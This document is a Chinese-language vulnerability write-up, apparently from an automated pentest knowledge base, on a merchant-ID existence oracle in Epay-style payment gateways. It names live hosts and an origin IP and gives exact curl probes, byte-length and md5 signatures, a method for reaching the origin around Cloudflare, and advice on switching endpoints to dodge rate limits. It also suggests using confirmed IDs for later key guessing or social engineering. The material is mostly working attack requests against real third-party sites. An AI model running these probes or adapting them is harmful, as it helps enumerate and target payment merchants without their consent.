# Epay 系 /api.php 商户 ID 存在性 oracle（先查 pre_user、后比 key）

## 一句话结论
零凭据请求 `/api.php?act=query`，服务端顺序是「先判商户存在性 → 再验签 / 比密钥」，因此不持任何密钥也能逐点标定任意 `pid`：
**不存在的 pid → 200 / 37B `{"code":-3,"msg":"商户ID不存在"}`；存在的 pid → 200 / 38B `{"code":-3,"msg":"商户密钥错误"}`。**
两者只差 1 字节，必须比长度 + md5 + 文案三者。

## 前置条件
- 外网可达的 Epay/彩虹易支付系 PHP 支付网关（本实例 Cloudflare 前置，源站 209.236.112.246）。
- 零账号 / 零 Cookie / 零 Authorization / 零签名。
- **必须直连**：`curl -sk --noproxy '*'`（必要时 `--resolve <host>:443:<origin-ip>`）。走平台代理会 TLS 失败或改写响应体 → 全阴性假结论。
- 桌面 Chrome UA；串行 ≥3s；只做点值抽样，不做 pid 区间枚举。

## 步骤 0：阴性对照（必做）
```bash
GET /api.php?act=zzqnosuchact
→ 200 / 27B / {"code":-5,"msg":"No Act!"}
```
拿到这一发才确认 act 分发器真实注册；否则后续 37B/38B 可能只是兜底页。

## 步骤 1：三档层序（决定性）
```bash
1) GET /api.php?act=query&pid=zzq_none9f3a&key=x
   → 200 / 40B  {"code":-3,"msg":"商户ID不能为空"}      ← 参数门（非数字）
2) GET /api.php?act=query&pid=1001&key=x
   → 200 / 37B  md5 75687568470d5a56cc861e96906604bf  {"code":-3,"msg":"商户ID不存在"}
3) GET /api.php?act=query&pid=1000&key=x
   → 200 / 38B  md5 b3119e374cfb76e05767502cf6ab7a8d  {"code":-3,"msg":"商户密钥错误"}
```
差分含义：若验签在商户查询之前，任意 pid 都应一律回「密钥错误/缺签名」；实测不同 pid 分两档 ⇒ 商户存在性判定在验签之前，构成匿名可用的商户 ID 存在性 oracle。pid=1000 越过存在性检查 ⇒ 本平台存活商户。

## 步骤 2：四分支同构（源码坐实）
```bash
GET  /api.php?act=query&pid=<id>&key=<任意>
GET  /api.php?act=orders&pid=<id>&key=<任意>
GET  /api.php?act=settle&pid=<id>&key=<任意>
POST /api.php?act=refund   body: pid=<id>&key=<任意>&money=0.01&trade_no=<任意>
```
四条均在同一点分叉（37B vs 38B），任选一条即可做 oracle；换 act 可规避单点限流。

离线源码（maajiko-Epay 系 upstream）坐实五处同构，顺序均为 `SELECT * FROM pre_user WHERE uid='{$pid}'` → 无行 exit「商户ID不存在」→ key 不等 exit「商户密钥错误」：
```
api.php:13-19   act=query
api.php:38-41   act=settle
api.php:63-66   act=order（无 sign 分支）
api.php:94-97   act=orders
api.php:121-124 act=refund
```

## 判据速查
| 观测（/api.php） | 结论 |
|---|---|
| 200 / 27B `{"code":-5,"msg":"No Act!"}` | 阴性对照通过，业务代码可达 |
| 200 / 40B「商户ID不能为空」 | 参数门（pid 非数字 / 未传） |
| 200 / **37B** / md5 `75687568…` /「商户ID不存在」 | pid 未注册 |
| 200 / **38B** / md5 `b3119e37…` /「商户密钥错误」 | pid 已注册（已过存在性判定） |
| 全部 pid 完全同形 / md5 全等 | oracle 不成立，或被边缘层统一改写 |

## 空 key / NULL 绕过：已证否
```
GET /api.php?act=query&pid=1000              → 38B「商户密钥错误」
GET /api.php?act=query&pid=1000&key=         → 38B「商户密钥错误」（同上 md5）
```
⇒ key 非空非 NULL，不存在空串 / NULL 松散比较绕过。签名含服务端 KEY，零凭据不可伪造下单报文，**止步于枚举**。

## 不构成 oracle 的同族入口 / 独立证伪
- `mapi.php`：仅 `(new \lib\api\Pay())->create()`，参数门在商户查询之前（实测非数字 pid 回 40B「商户ID不能为空」code:-1），不构成同档 oracle。
- `user/ajax.php`：`if($type==1 && is_numeric($user) && strlen($user)<=6) $type=0;`，type=1 查询为 `WHERE email=:user OR phone=:user` ⇒ **uid 不能作为账号密码登录名**（登录腿独立证伪，别再拿 uid 去撞登录）。
- `install/index.php:115`：`INSERT ... ('syskey', '".random(32)."')` ⇒ 商户 key/系统密钥 32 位随机，无弱派生面。

## 常见失败原因
1. **走平台代理 / 只打 Cloudflare 边缘**：响应被改写或拿到边缘页 → 全阴性。必须 `--noproxy '*'`（+ `--resolve` 到源站）。
2. **只比长度**：37B vs 38B 只差 1 字节；一律 `md5sum` + 文案双判。
3. **字段名写错**（key/sign/pid 拼错）会落到另一条分支，误得「无分叉」。
4. **没拿正控就落地**：先确认一个必然存在的 pid（本实例 1000）回 38B，再判目标 pid。
5. **把「商户密钥错误」当鉴权绕过**：它只证明 pid 存在，业务未执行、资金未动、无数据读取。
6. **请求过密被限流/空回**：降速重测，勿把限流当二分结论。
7. **跨实例套长度**：同族 fe.i6ls.com / pay.bei-bei.shop 字节判据各不相同（38B/41B/52B 等），必须现场标定。

## 影响与边界
- 零凭据、零 Cookie 判定任意 pid 是否真实存在；一旦确认存在，即可精确锚定后续授权内的密钥/口令验证、社工或与其它 uid oracle 交叉印证。
- 响应体不含任何 PII / 金额 / 密钥；未做 pid 区间枚举；未发起任何支付/退款/转账/提现。
- 严重度 medium（枚举面本身低，但为资金链路的定向打击提供打击面）。归类 info-expose；根因属 auth-validate control（验签未前置于业务前置检查）。

## 与同族条目的关系
- `i6ls-api-php-merchant-pid-existence-oracle-37b-38b`（fe.i6ls.com）：同源码模板，三组 md5（38B `b3119e37…`、37B `75687568…`、27B `70035b51…`）与本实例逐字节相同。
- `pay-ai-airdrop-api-php-merchant-pid-existence-oracle`、`pay-bei-bei-shop-api-php-merchant-pid-existence-oracle-befor`：同型不同实例，字节判据不同，不要跨实例套长度。
- 本条目对应 /api.php 面；同一实例的 `/pay/{func}/{pre_channel.id}/` 分发面见 `epay-pay-func-tradeno-reflect-static-method-no-whitelist`。

## 原始请求 / 回包留档（2026-11-12 17:03–17:08 UTC，task#218）
```http
GET /api.php?act=query&pid=1000&key=zzq_probe HTTP/1.1
Host: pay.clygen.com
(无 Cookie / 无 Authorization)

HTTP/1.1 200, 38B, md5 b3119e374cfb76e05767502cf6ab7a8d
{"code":-3,"msg":"商户密钥错误"}
```
```http
GET /api.php?act=query&pid=1001&key=zzq_probe HTTP/1.1
Host: pay.clygen.com

HTTP/1.1 200, 37B, md5 75687568470d5a56cc861e96906604bf
{"code":-3,"msg":"商户ID不存在"}
```
```http
GET /api.php?act=zzqnosuchact HTTP/1.1
Host: pay.clygen.com

HTTP/1.1 200, 27B
{"code":-5,"msg":"No Act!"}
```
原始响应体落盘 `/root/artex/data/tasks/218/i115448/resp/`（历史实例 `/root/artex/data/tasks/211/i108618/`）。